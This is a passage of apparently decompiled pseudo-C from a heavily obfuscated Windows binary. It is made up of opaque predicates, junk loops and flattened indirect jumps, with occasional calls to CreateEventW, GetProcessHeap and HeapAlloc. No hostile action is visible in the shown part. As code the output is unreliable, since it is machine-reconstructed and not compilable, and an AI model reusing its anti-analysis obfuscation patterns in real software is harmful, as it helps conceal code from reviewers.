                    /* WARNING: Could not recover jumptable at 0x00014007fe2f. Too many branches */
                    /* WARNING: Treating indirect jump as call */
            (*UNRECOVERED_JUMPTABLE_00)(0,UNRECOVERED_JUMPTABLE_00);
            return;
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) = (int)auStack_68 + iVar13 + 0x40dd1c83;
          *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfe8) = 0;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1108) =
               ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                 (int)auStack_68 + 0x14eb + iVar13 ^ 0x6fa4abaa) * 0xc1c183d >> 0xd & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1108) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x1104) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1104) & 1) != 0);
            *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xf28) = 0x14007ff94;
                    /* WARNING: Could not recover jumptable at 0x00014007ff92. Too many branches */
                    /* WARNING: Treating indirect jump as call */
            (**(code **)((longlong)auStack_68 + lVar17 + 0xf28))();
            return;
          }
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1100) =
               (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                 (int)auStack_68 + 0x14eb + iVar13) + 0x41b9c906 ^ 0x856885c6) * -0x7599f800 >> 0x18
               & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1100) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x10fc) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10fc) & 1) != 0);
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + iVar13 + -0xcd86455;
          *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xff8) = 0;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x10f8) =
               (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                 (int)auStack_68 + 0x14eb + iVar13) + 0x121c5fb3 ^ 0x753b2703) * 0x3bc58800 >> 0xe &
               1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10f8) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x10f4) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10f4) & 1) != 0);
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + iVar13 + 0xa2ca6d1;
          bVar25 = *(byte *)((longlong)auStack_68 + lVar17 + 0x14c3);
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13;
          uVar27 = uVar14 - 0xaa2a59;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x10f0) =
               (uVar27 + (uVar14 ^ uVar27) * -0xaa2a59 >> 2 & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10f0) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 +
                       (ulonglong)
                       (uint)((*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + -0x19c86ac5) -
                             (*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + -0x19c86ac5)) +
                       lVar17 + 0x10ec) = uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10ec) & 1) != 0);
          }
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0xf3ca9bc2;
          uVar27 = uVar14 + 0xd69a2c09;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x10e8) =
               (uVar27 + (uVar14 ^ uVar27) * -0x2965d3f7 >> 0x1c & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10e8) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 +
                       (ulonglong)
                       (uint)((*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + -0x1c46cbeb) -
                             (*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + -0x1c46cbeb)) +
                       lVar17 + 0x10e4) = uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10e4) & 1) != 0);
            *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xef8) = 0x1400802fa;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xef8);
                    /* WARNING: Could not recover jumptable at 0x0001400802f8. Too many branches */
                    /* WARNING: Treating indirect jump as call */
            (*UNRECOVERED_JUMPTABLE_00)(UNRECOVERED_JUMPTABLE_00);
            return;
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) = (int)auStack_68 + iVar13 + 0xd27a101;
          if ((bVar25 & 1) == 0) {
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xd2cba5f4;
            uVar27 = uVar14 + 0x756bacdf;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x10e0) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x756bacdf >> 7 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10e0) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 +
                         (ulonglong)
                         (*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0x6a7db63bU ^
                         *(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0x6a7db63bU) + lVar17 +
                         0x10dc) = uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10dc) & 1) != 0);
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x66299da1;
            uVar27 = uVar14 + 0x91aacd33;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x10d8) =
                 (uVar27 + (uVar14 ^ uVar27) * -0x6e5532cd >> 0x10 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10d8) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x10d4) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10d4) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) = (int)auStack_68 + iVar13 + 0x6466c007
            ;
            *(code **)((longlong)auStack_68 + lVar17 + 0xe00) = CreateEventW_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xe00);
            *(undefined8 *)(puVar35 + -0x28) = 0x1400804b0;
            DAT_1400bb7c8 = (HANDLE)(*UNRECOVERED_JUMPTABLE_00)(0,1,0,0);
            *(bool *)((longlong)auStack_68 + lVar17 + 0x10d0) =
                 (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13) + 0xc38ca1bf ^ 0x40181649) * -0x5a404800 >>
                  0xe & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10d0) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x10cc) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10cc) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) =
                 (int)auStack_68 + iVar13 + -0x706c8313;
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xa837963c;
            uVar27 = uVar14 + 0x254374b;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x10c8) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x254374b >> 0x10 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10c8) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x10c4) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10c4) & 1) != 0);
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x16543d5e;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x10c0) =
                 ((uVar14 * 0xc6ab480 ^ uVar14 * -0xfe72a97 >> 0xd) >> 8 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10c0) & 1) == 0) {
              *(undefined1 **)((longlong)auStack_68 + lVar17 + 0xed0) = &LAB_1400806aa;
              UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xed0);
                    /* WARNING: Could not recover jumptable at 0x0001400806a8. Too many branches */
                    /* WARNING: Treating indirect jump as call */
              (*UNRECOVERED_JUMPTABLE_00)(0,UNRECOVERED_JUMPTABLE_00);
              return;
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) =
                 (int)auStack_68 + iVar13 + -0x60331073;
            *(code **)((longlong)auStack_68 + lVar17 + 0xe68) = CreateEventW_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xe68);
            *(undefined8 *)(puVar35 + -0x28) = 0x14008075a;
            DAT_1400bb7d0 = (*UNRECOVERED_JUMPTABLE_00)(0,1,0,0);
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x8363e47b;
            uVar27 = uVar14 + 0xef45dcdd;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x10b8) =
                 (uVar27 + (uVar14 ^ uVar27) * -0x10ba2323 >> 0x1c & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10b8) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x10b4) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10b4) & 1) != 0);
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xe5e3b476;
            uVar27 = uVar14 + 0x2044f1d1;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x10b0) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x2044f1d1 >> 0x13 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10b0) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x10ac) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10ac) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) =
                 (int)auStack_68 + iVar13 + -0x3c50146d;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x10a8) =
                 (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13) + 0xa0ec7e54 ^ 0x3f746055) * -0x3f0ff800 >>
                  0x15 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10a8) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x10a4) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10a4) & 1) != 0);
            }
            *(bool *)((longlong)auStack_68 + lVar17 + 0x10a0) =
                 ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0x5ea85447) * -0x6e8d56d9 >> 0xf & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x10a0) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x109c) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x109c) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) =
                 (int)auStack_68 + iVar13 + -0x5d1d7ae5;
            LOCK();
            DAT_1400bb7d8 = 0;
            UNLOCK();
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1098) =
                 (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13) + 0x79422819 ^ 0x24263352) * 0x5d641b4b >>
                  0x18 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1098) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x1094) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1094) & 1) != 0);
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x583f11ef;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1090) =
                 ((uVar14 * -0x6e7e4280 ^ uVar14 * 0xb23037b >> 0xd) >> 10 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1090) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x108c) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x108c) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d4) = (int)auStack_68 + iVar13 + 0x4918e6ed
            ;
            *(code **)((longlong)auStack_68 + lVar17 + 0xea0) = GetProcessHeap_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xea0);
            *(undefined8 *)(puVar35 + -0x28) = 0x140080c3f;
            uVar43 = (*UNRECOVERED_JUMPTABLE_00)();
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1088) =
                 (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13) + 0x223395e6 ^ 0xef4bd950) * -0x3287b349 >>
                  0x18 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1088) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x1084) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1084) & 1) != 0);
            }
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1080) =
                 ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0xbe0017bc) * 0x55275fbf >> 0xf & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1080) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x107c) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x107c) & 1) != 0);
            }
            uVar14 = (int)auStack_68 + 0x14eb + iVar13;
            bVar48 = uVar14 * uVar14 * 4 == uVar14 * 2 * uVar14 * 2;
            uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xa81781ac;
            uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xa81781ac;
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar14) + 0x9272e265 ^
                 0xb56b257) * 0x79245033 >> 0x1b & 1) == 0) {
              bVar48 = bVar48 && (uVar27 * -0x62ff6680 ^ uVar27 * 0x693a0133 >> 0xd) ==
                                 (uVar37 * -0x62ff6680 ^ uVar37 * 0x693a0133 >> 0xd);
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xc65975a1;
            uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xc65975a1;
            uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xa94d309;
            uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xa94d309;
            puVar36 = puVar35;
            if (!(bool)((bVar48 | (uVar14 * 0x13abf980 ^ uVar14 * 0x1e2757f3 >> 0xd) ==
                                  (uVar27 * 0x13abf980 ^ uVar27 * 0x1e2757f3 >> 0xd) + 1) &
                       (bVar48 | (uVar37 * 0x2177dd80 ^ uVar37 * 0x3c42efbb >> 0xd) ==
                                 (uVar42 * 0x2177dd80 ^ uVar42 * 0x3c42efbb >> 0xd)))) {
              *(undefined8 *)(puVar35 + -8) = 0x140080f15;
              lVar18 = FUN_1400a69b0();
              lVar18 = -lVar18;
              puVar28 = (uint *)(puVar35 + lVar18);
              *(undefined8 *)(puVar35 + lVar18 + -8) = 0x140080f25;
              lVar19 = FUN_1400a69b0();
              lVar19 = -lVar19;
              pdVar32 = (double *)(puVar35 + lVar19 + lVar18);
              *(undefined8 *)(puVar35 + lVar19 + lVar18 + -8) = 0x140080f35;
              lVar20 = FUN_1400a69b0();
              lVar20 = -lVar20;
              *puVar28 = 0xb539f446;
              uVar14 = (*puVar28 ^ 0x8f471a1b) * -0x61c8864f;
              uVar14 = uVar14 ^ uVar14 >> 7;
              *pdVar32 = (double)(int)uVar14;
              *puVar28 = (uint)(longlong)*pdVar32;
              puVar35[lVar20 + lVar19 + lVar18] = 0x52;
              puVar35[lVar20 + lVar19 + lVar18 + 1] = 0x66;
              puVar35[lVar20 + lVar19 + lVar18 + 2] = 0x59;
              puVar35[lVar20 + lVar19 + lVar18 + 3] = 0x5b;
              uVar43 = CONCAT44(uVar14,uVar14);
              *(undefined8 *)(puVar35 + lVar20 + lVar19 + lVar18 + -8) = 0x140080f91;
              lVar21 = FUN_1400a69b0();
              puVar36 = puVar35 + -lVar21 + lVar20 + lVar19 + lVar18;
              *(undefined8 *)(puVar35 + -lVar21 + lVar20 + lVar19 + lVar18) = uVar43;
              uVar43 = extraout_XMM0_Qa;
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d4) = (int)auStack_68 + iVar13 + 0x7dd03aa9
            ;
            *(code **)((longlong)auStack_68 + lVar17 + 0xe60) = HeapAlloc_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xe60);
            *(undefined8 *)(puVar36 + -0x28) = 0x140080fd2;
            uVar43 = (*UNRECOVERED_JUMPTABLE_00)(uVar43,8,0xc14);
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1078) =
                 ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0xd49cd572) * -0x28e58ba3 >> 0x12 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1078) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x1074) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1074) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d4) =
                 (int)auStack_68 + iVar13 + -0x5bfa0719;
            *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfe8) = uVar43;
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x26506f9d;
            uVar27 = uVar14 + 0x5a0efb02;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1070) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x5a0efb03 >> 0x1d & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1070) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x106c) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x106c) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) =
                 (int)auStack_68 + iVar13 + -0x72f4f987;
            lVar18 = *(longlong *)((longlong)auStack_68 + lVar17 + 0xfe8);
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xfee204f;
            uVar27 = uVar14 + 0x632dc91e;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1068) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x632dc91f >> 0xb & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1068) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x1064) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1064) & 1) != 0);
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xc965693f;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1060) =
                 ((uVar14 * 0x560d4880 ^ uVar14 * -0x4553e56f >> 0xd) >> 10 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1060) & 1) == 0) {
              *(undefined1 **)((longlong)auStack_68 + lVar17 + 0xf20) = &LAB_1400812c3;
              UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xf20);
                    /* WARNING: Could not recover jumptable at 0x0001400812c1. Too many branches */
                    /* WARNING: Treating indirect jump as call */
              (*UNRECOVERED_JUMPTABLE_00)(0,UNRECOVERED_JUMPTABLE_00);
              return;
            }
            uVar41 = (longlong)auStack_68 + lVar17 + 0x14eb;
            uVar37 = (uint)uVar41;
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar37 ^ 0xb4dbbc1f;
            uVar42 = DAT_1400c3820 +
                     uVar14 + 0x48bb36d6 + (uVar14 ^ uVar14 + 0x48bb36d6) * 0x48bb36d7;
            uVar30 = (ulonglong)*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) * 0xc;
            uVar45 = (uVar41 & 0xffffffff) * 0x37;
            uVar41 = (ulonglong)DAT_1400c3820 * 0x1f;
            uVar40 = uVar30 + uVar45 + uVar41;
            auVar1._8_8_ = 0;
            auVar1._0_8_ = uVar40;
            uVar29 = uVar30 % 0x1fd + uVar45 % 0x1fd + uVar41 % 0x1fd;
            auVar2._8_8_ = 0;
            auVar2._0_8_ = uVar29;
            bVar48 = uVar40 % 0xfb == (uVar30 % 0xfb + uVar45 % 0xfb + uVar41 % 0xfb) % 0xfb &&
                     (((int)uVar40 + SUB164(auVar1 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd ^
                      (int)uVar29 + SUB164(auVar2 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd) & 0xffffU
                     ) == 0;
            uVar14 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x404a359U ^ 0xc5986020;
            uVar27 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x404a359U ^ 0xc5986020;
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar37) + 0x3fdd3723 ^
                 0xde77cf1e) * -0x1e5507c3 & 0x80000000) == 0) {
              bVar48 = bVar48 && (uVar14 * -0x19e43800 | uVar14 * -0x3e633c87 >> 0x15) ==
                                 (uVar27 * -0x19e43800 | uVar27 * -0x3e633c87 >> 0x15);
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xc0881a79;
            uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xc0881a79;
            uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x564eae53;
            uVar38 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x564eae53;
            puVar35 = puVar36;
            DAT_1400c3820 = uVar42;
            if (!(bool)((bVar48 | uVar14 + 0xcb04833b + (uVar14 ^ uVar14 + 0xcb04833b) * -0x34fb7cc5
                                  == uVar27 + 0xcb04833c +
                                     (uVar27 ^ uVar27 + 0xcb04833b) * -0x34fb7cc5) &
                       (bVar48 | (uVar37 * -0x3bb01380 ^ uVar37 * -0x4776027 >> 0xd) ==
                                 (uVar38 * -0x3bb01380 ^ uVar38 * -0x4776027 >> 0xd)))) {
              *(undefined8 *)(puVar36 + -8) = 0x140081595;
              lVar19 = FUN_1400a69b0();
              lVar19 = -lVar19;
              puVar28 = (uint *)(puVar36 + lVar19);
              *(undefined8 *)(puVar36 + lVar19 + -8) = 0x1400815a5;
              lVar20 = FUN_1400a69b0();
              lVar20 = -lVar20;
              pdVar32 = (double *)(puVar36 + lVar20 + lVar19);
              *(undefined8 *)(puVar36 + lVar20 + lVar19 + -8) = 0x1400815b5;
              lVar21 = FUN_1400a69b0();
              lVar21 = -lVar21;
              *puVar28 = 0x85f513e3;
              uVar14 = (*puVar28 ^ 0xeed7d346) * -0x61c8864f;
              uVar14 = uVar14 ^ uVar14 >> 7;
              *pdVar32 = (double)(int)uVar14;
              *puVar28 = (uint)(longlong)*pdVar32;
              puVar36[lVar21 + lVar20 + lVar19] = 0x24;
              puVar36[lVar21 + lVar20 + lVar19 + 1] = 0x28;
              puVar36[lVar21 + lVar20 + lVar19 + 2] = 0x6f;
              puVar36[lVar21 + lVar20 + lVar19 + 3] = 2;
              uVar43 = CONCAT44(uVar14,uVar14);
              *(undefined8 *)(puVar36 + lVar21 + lVar20 + lVar19 + -8) = 0x14008160f;
              lVar22 = FUN_1400a69b0();
              puVar35 = puVar36 + -lVar22 + lVar21 + lVar20 + lVar19;
              *(undefined8 *)(puVar36 + -lVar22 + lVar21 + lVar20 + lVar19) = uVar43;
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) = (int)auStack_68 + iVar13 + 0x45673a89
            ;
            if (lVar18 == 0) {
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                       (int)auStack_68 + 0x14eb + iVar13 ^ 0x2d19f67e;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x1058) =
                   ((uVar14 * -0x1de7e080 ^ uVar14 * 0x65c4303f >> 0xd) >> 0xb & 1) == 0;
              if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1058) & 1) == 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                  *(bool *)((longlong)auStack_68 + lVar17 + 0x1054) =
                       uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
                } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1054) & 1) != 0);
              }
              uVar41 = (longlong)auStack_68 + lVar17 + 0x14eb;
              uVar37 = (uint)uVar41;
              uVar41 = uVar41 & 0xffffffff;
              uVar14 = (*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar37) + 0xa0ec089f ^
                       0x1002ec28;
              uVar42 = DAT_1400c3820 + (uVar14 * 0x7725b800 | uVar14 * -0x4f111b49 >> 0x15);
              uVar29 = (ulonglong)DAT_1400c3820 * 0x39;
              uVar30 = uVar41 * 0x56 + uVar29;
              uVar40 = uVar41 * 0x56 + ((uVar41 * 0x2f) / 0xfb) * -0xfb +
                       ((uVar41 * 0x27) / 0xfb) * -0xfb + uVar29 % 0xfb;
              auVar3._8_8_ = 0;
              auVar3._0_8_ = uVar40;
              uVar41 = uVar41 * 0x56 + ((uVar41 * 0x2f) / 0x1fd) * -0x1fd +
